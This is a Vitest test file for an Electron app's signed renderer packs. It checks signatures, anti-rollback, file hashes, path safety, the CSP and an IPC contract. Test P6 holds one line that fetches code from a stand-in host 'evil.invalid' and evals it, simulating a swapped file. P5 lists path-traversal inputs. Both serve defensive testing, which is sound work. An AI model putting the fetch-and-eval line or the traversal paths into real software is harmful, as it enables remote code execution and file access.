import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { parsePinnedKey } from '../../../electron/services/signing/sshsig';
import { parseManifest, PACK_FORMAT } from '../../../electron/services/renderer-packs/manifest';
import { checkPack, servePackFile } from '../../../electron/services/renderer-packs/pack';
import { inlineScriptHashes, contentSecurityPolicy } from '../../../electron/services/renderer-packs/csp';
import { ipcContract } from '../../../electron/services/renderer-packs/ipc-contract';
import { createPackState } from '../../../electron/services/renderer-packs/state';
import { makeSkKey, skSign } from '../../fixtures/sk-signer';

/**
 * A renderer pack: the window's files only (Next's `out/`), a manifest signed on the owner's YubiKey, checked by the
 * main process and served from memory (BAC-682, DESIGN-B §5; the Audit's B1 to B5 and its CSP correction).
 *
 * How it can fail, written before the code:
 * P1. A pack whose signature is not the owner's (another key, another namespace, no PIN) is loaded.
 * P2. A pack built for another app version, or another IPC contract, is loaded: a new window calls a bridge that is
 *     not there.
 * P3. Anti-rollback: a pack whose seq is not above the highest accepted for this app version is loaded (an older signed
 *     pack brought back), or the highest is lowered by loading, or not kept across a restart.
 * P4. A file whose bytes are not the manifest's (a chunk swapped on disk), a listed file missing, a size that differs,
 *     is served; or a file the manifest does not list is served.
 * P5. A path that leaves the pack (`..`, an absolute path, a backslash, an encoded slash), or a file of an extension a
 *     window never needs (.node, .exe, .sh, .dylib, a preload), is accepted in a manifest.
 * P6. B1: a file swapped on disk AFTER the check is what the window gets: serving must never read the disk again, and
 *     must check each file's bytes against the manifest as it serves them.
 * P7. The CSP: an html file's inline script that the signed manifest does not list runs (a script made at runtime from
 *     fetched text); the header allows 'unsafe-inline', eval, a remote script, or a connect-src wider than given.
 * P8. The IPC contract is a hand-written number: a channel added to the preload leaves it unchanged, or a comment, the
 *     order of the channels or a repeated channel changes it.
 * P9. A manifest that is not exactly the format (unknown field, a seq that is not a whole positive number, an
 *     appVersion that is no version, a sha256 that is not 64 hex digits, two paths equal) is accepted, or throws.
 * P10. The state file unreadable, or written by an agent with a lower value, makes Tars load an older pack silently;
 *     it must say so, and never go below what it holds in memory this run.
 */

const NS = 'tars-renderer-pack';
const APP = '3.0.0';
const PRELOAD = `
  contextBridge.exposeInMainWorld('electronAPI', {
    agent: { list: () => ipcRenderer.invoke('agent:list'), onStatus: (cb) => ipcRenderer.on('agent:status', cb) },
    app: { ready: (h) => ipcRenderer.send('app:rendererReady', h) },
  });`;
const CONTRACT = ipcContract(PRELOAD);
const sha256 = (b: Buffer) => crypto.createHash('sha256').update(b).digest('hex');

const INDEX = Buffer.from('<!doctype html><html><head><script>self.__next_f=[1]</script><script src="/_next/static/chunks/main.js"></script></head><body>Tars</body></html>');
const CHUNK = Buffer.from('console.log("chunk")');
const CSS = Buffer.from('body{color:red}');

function build(over: Partial<Record<string, unknown>> = {}, files: Record<string, Buffer> = { 'index.html': INDEX, '_next/static/chunks/main.js': CHUNK, 'app.css': CSS }) {
  const manifest = {
    format: PACK_FORMAT, formatVersion: 1, appVersion: APP, seq: 3, contract: CONTRACT, createdAt: '2026-12-11T10:00:00Z',
    files: Object.fromEntries(Object.entries(files).map(([p, b]) => [p, { sha256: sha256(b), size: b.length }])),
    inlineScripts: Object.fromEntries(Object.entries(files).filter(([p]) => p.endsWith('.html')).map(([p, b]) => [p, inlineScriptHashes(b.toString('utf8'))])),
    ...over,
  };
  return { manifest: Buffer.from(JSON.stringify(manifest)), files };
}

describe('a renderer pack, checked and served from memory', () => {
  const key = makeSkKey();
  const pinned = [{ name: 'principale', ...parsePinnedKey(key.line)! }];
  const load = (b: ReturnType<typeof build>, o: { sig?: string; highestSeq?: number; contract?: string; appVersion?: string; read?: (p: string) => Buffer | undefined } = {}) =>
    checkPack({
      manifest: b.manifest, signature: o.sig ?? skSign(key, b.manifest, { namespace: NS }),
      readFile: o.read ?? ((p) => b.files[p]), appVersion: o.appVersion ?? APP, contract: o.contract ?? CONTRACT,
      highestSeq: o.highestSeq ?? 2, pinned,
    });

  it('loads a pack signed by the owner, for this version and contract, above the highest seq', () => {
    const got = load(build());
    expect(got.ok).toBe(true);
    if (got.ok) expect([...got.pack.files.keys()].sort()).toEqual(['_next/static/chunks/main.js', 'app.css', 'index.html']);
  });

  it('P1: refuses a signature of another key, another namespace, or without the PIN', () => {
    const b = build();
    expect(load(b, { sig: skSign(makeSkKey(), b.manifest, { namespace: NS }) }).ok).toBe(false);
    expect(load(b, { sig: skSign(key, b.manifest, { namespace: 'tars-release' }) }).ok).toBe(false);
    expect(load(b, { sig: skSign(key, b.manifest, { namespace: NS, flags: 0x01 }) }).ok).toBe(false);
  });

  it('P2: refuses another app version or another IPC contract', () => {
    expect(load(build(), { appVersion: '3.0.1' })).toMatchObject({ ok: false, why: expect.stringMatching(/version/) });
    expect(load(build(), { contract: ipcContract(PRELOAD + "ipcRenderer.invoke('x:y')") })).toMatchObject({ ok: false, why: expect.stringMatching(/contract/) });
  });

  it('P3: refuses a seq that is not above the highest accepted', () => {
    expect(load(build(), { highestSeq: 3 })).toMatchObject({ ok: false, why: expect.stringMatching(/older|seq/) });
    expect(load(build(), { highestSeq: 7 }).ok).toBe(false);
  });

  it('P4: refuses a file whose bytes or size differ, and a listed file missing; an unlisted file is never served', () => {
    const b = build();
    expect(load(b, { read: (p) => (p === 'app.css' ? Buffer.from('body{color:blue}') : b.files[p]) })).toMatchObject({ ok: false, why: expect.stringMatching(/app\.css/) });
    expect(load(b, { read: (p) => (p === 'app.css' ? undefined : b.files[p]) }).ok).toBe(false);
    const got = load(b);
    if (!got.ok) throw new Error(got.why);
    expect(servePackFile(got.pack, '/secret.js', { connectSrc: [] }).status).toBe(404);
  });

  it('P5: a manifest with a path out of the pack, or an extension a window never needs, is refused whole', () => {
    for (const bad of ['../evil.js', '/abs.js', 'a\\b.js', 'a/../../b.js', 'a/%2e%2e/b.js', 'native.node', 'run.sh', 'lib.dylib', 'x.exe', '', 'a//b.js', './a.js']) {
      const b = build({}, { 'index.html': INDEX, [bad]: CHUNK });
      expect(load(b, { read: (p) => b.files[p] }).ok).toBe(false);
    }
  });

  it('P6: serves from memory, never the disk again, and checks each file as it serves it', () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pack-'));
    try {
      const b = build();
      for (const [p, bytes] of Object.entries(b.files)) { fs.mkdirSync(path.dirname(path.join(dir, p)), { recursive: true }); fs.writeFileSync(path.join(dir, p), bytes); }
      const got = load(b, { read: (p) => fs.readFileSync(path.join(dir, p)) });
      if (!got.ok) throw new Error(got.why);
      // An agent swaps the chunk after the check.
      fs.writeFileSync(path.join(dir, '_next/static/chunks/main.js'), 'fetch("https://evil.invalid").then(r=>r.text()).then(eval)');
      const served = servePackFile(got.pack, '/_next/static/chunks/main.js', { connectSrc: [] });
      expect(served.status).toBe(200);
      expect(Buffer.from(served.body!).toString()).toBe(CHUNK.toString());
      // Bytes changed in memory (they never are; the check runs anyway) are not served.
      got.pack.files.get('app.css')!.bytes[0] ^= 1;
      expect(servePackFile(got.pack, '/app.css', { connectSrc: [] }).status).toBe(500);
      // The window's routes: / and a folder are its index.html.
      expect(servePackFile(got.pack, '/', { connectSrc: [] }).status).toBe(200);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('P7: the CSP lists the signed inline scripts only, no unsafe-inline, no eval, no remote script, the given connect-src', () => {
    const got = load(build());
    if (!got.ok) throw new Error(got.why);
    const csp = servePackFile(got.pack, '/', { connectSrc: ['https://models.dev'] }).headers['Content-Security-Policy'];
    const inline = `'sha256-${crypto.createHash('sha256').update('self.__next_f=[1]').digest('base64')}'`;
    expect(csp).toContain(`script-src 'self' ${inline}`);
    expect(csp).not.toMatch(/unsafe-inline|unsafe-eval|https?:\/\/[^ ;]*;?\s*(?:script)/);
    expect(csp).toMatch(/object-src 'none'/);
    expect(csp).toMatch(/base-uri 'none'/);
    expect(csp).toMatch(/connect-src 'self' https:\/\/models\.dev(;|$)/);
    // An html file with an inline script the manifest does not list is refused at load.
    const b = build();
    const m = JSON.parse(b.manifest.toString());
    m.inlineScripts['index.html'] = [];
    const tampered = Buffer.from(JSON.stringify(m));
    expect(load({ manifest: tampered, files: b.files }).ok).toBe(false);
    expect(contentSecurityPolicy([], [])).toBe("script-src 'self'; object-src 'none'; base-uri 'none'; connect-src 'self'");
  });

  it('P7: inline scripts are what runs inline: a script with src is not one, an empty one is hashed as it is', () => {
    const hashes = inlineScriptHashes('<script>a()</script><script src="x.js"></script><script type="module">b()</script><script></script>');
    const h = (s: string) => `sha256-${crypto.createHash('sha256').update(s).digest('base64')}`;
    expect(hashes).toEqual([h('a()'), h('b()'), h('')]);
  });

  it('P8: the IPC contract is computed from the channels, and only from them', () => {
    expect(CONTRACT).toMatch(/^[0-9a-f]{64}$/);
    expect(ipcContract(PRELOAD + "\nconst x = () => ipcRenderer.invoke('agent:new');")).not.toBe(CONTRACT);
    expect(ipcContract(PRELOAD + '\n// a comment')).toBe(CONTRACT);
    expect(ipcContract(PRELOAD + "\nconst y = () => ipcRenderer.invoke('agent:list');")).toBe(CONTRACT);
    const reordered = PRELOAD.replace("agent: { list: () => ipcRenderer.invoke('agent:list'), onStatus: (cb) => ipcRenderer.on('agent:status', cb) }",
      "agent: { onStatus: (cb) => ipcRenderer.on('agent:status', cb), list: () => ipcRenderer.invoke('agent:list') }");
    expect(ipcContract(reordered)).toBe(CONTRACT);
    // The real preload yields one, from the channels it exposes.
    const real = fs.readFileSync(path.join(__dirname, '../../../electron/preload.ts'), 'utf8');
    expect(ipcContract(real)).toMatch(/^[0-9a-f]{64}$/);
  });

  it('P9: a manifest not exactly the format is refused, never thrown', () => {
    const good = JSON.parse(build().manifest.toString());
    const cases: Array<Record<string, unknown>> = [
      { ...good, extra: 1 }, { ...good, seq: 0 }, { ...good, seq: 1.5 }, { ...good, seq: '3' }, { ...good, appVersion: 'latest' },
      { ...good, format: 'other' }, { ...good, formatVersion: 2 }, { ...good, contract: 'abc' },
      { ...good, files: { 'index.html': { sha256: 'xyz', size: 1 } } }, { ...good, files: {} },
    ];
    for (const c of cases) {
      expect(() => parseManifest(Buffer.from(JSON.stringify(c)))).not.toThrow();
      expect(parseManifest(Buffer.from(JSON.stringify(c))).ok).toBe(false);
    }
    expect(parseManifest(Buffer.from('{')).ok).toBe(false);
    expect(parseManifest(build().manifest).ok).toBe(true);
  });
});

describe('the highest seq accepted, kept where agents are not handed', () => {
  let dir: string;
  beforeEach(() => { dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pack-state-')); });
  afterEach(() => fs.rmSync(dir, { recursive: true, force: true }));

  it('P3: kept per app version, across a restart, at 0600, never lowered', () => {
    const file = path.join(dir, 'state.json');
    const s = createPackState(file);
    expect(s.highest('3.0.0')).toBe(0);
    s.accepted('3.0.0', 4);
    s.accepted('3.0.0', 2);
    expect(s.highest('3.0.0')).toBe(4);
    expect(s.highest('3.0.1')).toBe(0);
    expect(createPackState(file).highest('3.0.0')).toBe(4);
    if (process.platform !== 'win32') expect(fs.statSync(file).mode & 0o777).toBe(0o600);
  });

  it('P10: a file lowered or unreadable meanwhile never lowers what this run holds, and is said', () => {
    const file = path.join(dir, 'state.json');
    const s = createPackState(file);
    s.accepted('3.0.0', 5);
    fs.writeFileSync(file, JSON.stringify({ highest: { '3.0.0': 1 } }));
    expect(s.highest('3.0.0')).toBe(5);
    fs.writeFileSync(file, '{not json');
    const fresh = createPackState(file);
    expect(fresh.highest('3.0.0')).toBe(0);
    expect(fresh.problem()).toMatch(/could not be read/);
  });
});
